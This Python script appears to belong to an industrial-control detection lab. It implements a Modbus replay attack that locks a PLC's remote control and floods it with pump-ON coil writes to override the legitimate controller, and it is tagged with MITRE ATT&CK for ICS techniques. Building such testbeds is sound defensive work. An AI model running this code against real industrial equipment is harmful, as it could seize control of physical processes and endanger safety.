"""Attack 3 - Replay / spoofed control.

Records a legitimate-looking pump command and replays it repeatedly at high rate to
hold the actuator in the attacker's chosen state, drowning out the controller. Modbus
has no session authentication, so a replayed write is indistinguishable to the PLC from
the real thing - the detection has to come from the network layer.

MITRE ATT&CK for ICS:
  T0831 Manipulation of Control
  T0856 Spoof Reporting Message (analog on the command path)
"""
from __future__ import annotations

import argparse
import logging
import time

from _client import attacker_client

logger = logging.getLogger("gridwatch.attack.replay")

CO_PUMP_RUN = 0
CO_REMOTE_LOCK = 3


def run(host: str, port: int, bursts: int) -> None:
    c = attacker_client(host, port)
    logger.warning("holding remote_lock and replaying pump-ON write x%d", bursts)
    c.write_coil(address=CO_REMOTE_LOCK, value=True, slave=1)
    for i in range(bursts):
        c.write_coil(address=CO_PUMP_RUN, value=True, slave=1)
        if i % 10 == 0:
            logger.info("replay burst %d/%d", i, bursts)
        time.sleep(0.05)
    c.close()
    logger.warning("replay complete")


def main() -> None:
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=5020)
    p.add_argument("--bursts", type=int, default=40)
    args = p.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(asctime)s %(name)s %(levelname)s %(message)s")
    run(args.host, args.port, args.bursts)


if __name__ == "__main__":
    main()
